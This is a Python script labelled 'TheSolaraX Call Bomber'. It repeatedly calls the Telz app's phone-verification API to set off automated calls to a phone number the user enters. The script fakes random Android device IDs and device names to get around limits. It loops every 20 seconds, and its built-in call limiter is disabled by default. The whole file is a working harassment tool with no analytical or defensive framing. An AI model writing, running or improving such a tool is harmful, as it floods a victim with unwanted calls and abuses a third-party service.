# thesolarax thesolarax thesolarax thesolarax thesolarax thesolarax
import requests, json, time, uuid # thex thex thex
from threading import Lock
from cfonts import render

# thesolara thesolara thesolara
print(render('{SolaraX}', colors=['white', 'cyan'], align='center'))

thesolarax_Y = '\033[92m' # thex
thesolara_S = '\033[45m' # thesolara
thex_K = '\033[31m' # thesolarax
thesolarax_B = '\033[37m' # thex
thex_G = '\033[1;30;40m'
thesolara_h = '\033[1m'
thex_c = '\033[96m'

print(thex_G + '\t\t thesolarax - TheSolaraX Call Bomber\n') # thex

MODE = "TEST_RANDOM_IDS" # thex
thesolarax_GOKU = 300 # thesolara

class TheSolaraX_Limiter: # thesolara
    def __init__(self, thex_limit=300):
        self.thex_limit = float(thex_limit) # thesolarax - sutyen ismi thex_limit ile degistirildi
        self.thesolarax_Beyond = {} # thex
        self.thesolara_lock = Lock()

    def thex_can_call(self, thesolarax_num): # thesolarax
        thesolara_time = time.time()
        with self.thesolara_lock:
            thex_check = self.thesolarax_Beyond.get(thesolarax_num)
            if thex_check is None or (thesolara_time - thex_check) >= self.thex_limit:
                self.thesolarax_Beyond[thesolarax_num] = thesolara_time
                return True
            else:
                return False

thesolarax_limit = TheSolaraX_Limiter(thex_limit=thesolarax_GOKU) # thex

class TheSolaraX_Client: # thesolarax thex
    thesolara_url = "https://api.telz.com/"
    thex_headers = {'User-Agent': "Telz-Android/17.5.33", 'Accept-Encoding': "gzip", 'Content-Type': "application/json; charset=UTF-8"}
    
    def __init__(self, thex_id=None, thesolara_ver="17.5.33", thex_os="android", thesolara_os_v="15"):
        if MODE == "TEST_RANDOM_IDS" and thex_id is None: thex_id = self.thex_random_id()
        self.thex_id = thex_id or "13e50e93a6399e67" # thesolarax
        self.thesolara_ver = thesolara_ver # thex
        self.thex_os = thex_os
        self.thesolara_os_v = thesolara_os_v
        self.thex_uuid = str(uuid.uuid4())
        self.thesolara_session = requests.Session()

    @staticmethod
    def thex_random_id(): return uuid.uuid4().hex[:16] # thesolarax

    @staticmethod
    def thesolara_device_name():
        thex_list = ["Pixel", "Xiaomi", "Samsung", "OnePlus", "Moto"]
        return f"{thex_list[int(uuid.uuid4().int % len(thex_list))]}-{uuid.uuid4().hex[:6]}"

    def thex_gonder(self, thesolara_endpoint, thex_data, thesolara_timeout=10.0):
        thex_url = self.thesolara_url + thesolara_endpoint # thesolarax
        thex_data = thex_data.copy()
        thex_data.update({"android_id": self.thex_id, "app_version": self.thesolara_ver, "os": self.thex_os, "os_version": self.thesolara_os_v, "ts": int(time.time() * 1000), "uuid": self.thex_uuid})
        thesolara_res = self.thesolara_session.post(thex_url, data=json.dumps(thex_data), headers=self.thex_headers, timeout=thesolara_timeout)
        if thesolara_res.status_code == 429: thex_retry = thesolara_res.headers.get("Retry-After", "?"); raise RuntimeError(f"thesolarax: {thex_retry} saniye sonra dene")
        thesolara_res.raise_for_status()
        try: return thesolara_res.json()
        except ValueError: return thesolara_res.text

    def thex_auth_list(self): return self.thex_gonder("app/auth_list", {"event": "auth_list"}) # thesolara
    
    def thex_run(self, thesolara_dev=None, thex_ip4="10.1.10.1", thesolara_ip6="FE80::1", thex_lang="tr"):
        thesolara_dev = thesolara_dev or (self.thesolara_device_name() if MODE == "TEST_RANDOM_IDS" else "TheSolaraX-Device")
        return self.thex_gonder("app/run", {"event": "run", "device_name": thesolara_dev, "ipv4_address": thex_ip4, "ipv6_address": thesolara_ip6, "lang": thex_lang, "network_country": "tr", "network_type": "4G", "roaming": "no", "root": "no", "run_id": "", "sim_country": "tr"})

    def thex_stat_btns(self, thesolara_btn="on_reg_continue"): return self.thex_gonder("app/stat_btns", {"event": "stat_btns", "btn": thesolara_btn})

    def thex_validate(self, thesolara_phone, thex_reg="TR"): return self.thex_gonder("app/validate_phonenumber", {"event": "validate_phonenumber", "phone": thesolara_phone, "region": thex_reg})

    def thex_auth_call(self, thesolara_phone, thex_att="0", thesolara_lang="tr"):
        if MODE == "DEBOUNCE" and not thesolarax_limit.thex_can_call(thesolara_phone): raise RuntimeError(thex_K+f"thesolarax: {thesolarax_GOKU} saniye bekleyin!")
        return self.thex_gonder("app/auth_call", {"event": "auth_call", "phone": thesolara_phone, "attempt": thex_att, "lang": thesolara_lang})

if __name__ == "__main__": # thesolarax thex
    thex_green = '\033[92m'; thesolara_red = '\033[31m'; thex_white = '\033[37m'; thesolara_bold = '\033[1m'; thex_color = '\033[96m'
    # Girdi formatı +90555555... 
    thex_num = input(thesolara_bold + thesolarax_B + 'thesolarax - Numara (+90555555): ' + thex_color).strip() 
    thesolara_client = TheSolaraX_Client() # thex
    while True:
        try: # thesolarax thex thesolara
            print(f"{thex_num} [thex]:", thesolara_client.thex_auth_list())
            print(f"{thex_num} [thesolara]:", thesolara_client.thex_run())
            print(f"{thex_num} [thex_stat]:", thesolara_client.thex_stat_btns())
            print(f"{thex_num} [thex_val]:", thesolara_client.thex_validate(thex_num))
            print(f"{thex_num} [thesolarax]:", thesolara_client.thex_auth_call(thex_num))
            time.sleep(20)
        except Exception as thex_error: print(f"{thesolara_red}thex hata:{thex_white} {thex_error}"); time.sleep(5)
# thesolarax thex thesolara thesolarax thex thesolara thesolarax thex thesolara
